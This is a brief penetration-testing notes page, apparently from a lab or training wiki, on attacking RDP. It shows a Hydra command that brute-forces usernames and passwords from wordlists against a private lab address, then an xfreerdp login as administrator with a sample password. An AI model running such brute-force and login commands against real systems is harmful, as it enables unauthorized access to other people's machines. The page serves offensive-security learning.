---
icon: desktop
description: RDP brute force testing with Hydra and credentialed access with xfreerdp.
layout:
  description:
    visible: false
---

# RDP - Brute Force Attack

Use **Hydra** to brute force an RDP service with many username and password combinations.

Example of RDP brute force attack with Hydra:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/commmon_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt rdp://10.10.10.10 -s 3389
```

<figure><img src="../../.gitbook/assets/{39510357-5475-4D9A-A71A-D540962E45C3}.png" alt=""><figcaption></figcaption></figure>

* This command attempts to connect to `10.10.10.10` over port `3389` (RDP).
* To connect to an RDP server with valid credentials, use **xfreerdp**:

```bash
xfreerdp /u:administrator /p:qwertyuiop /v:10.10.10.10:3389
```
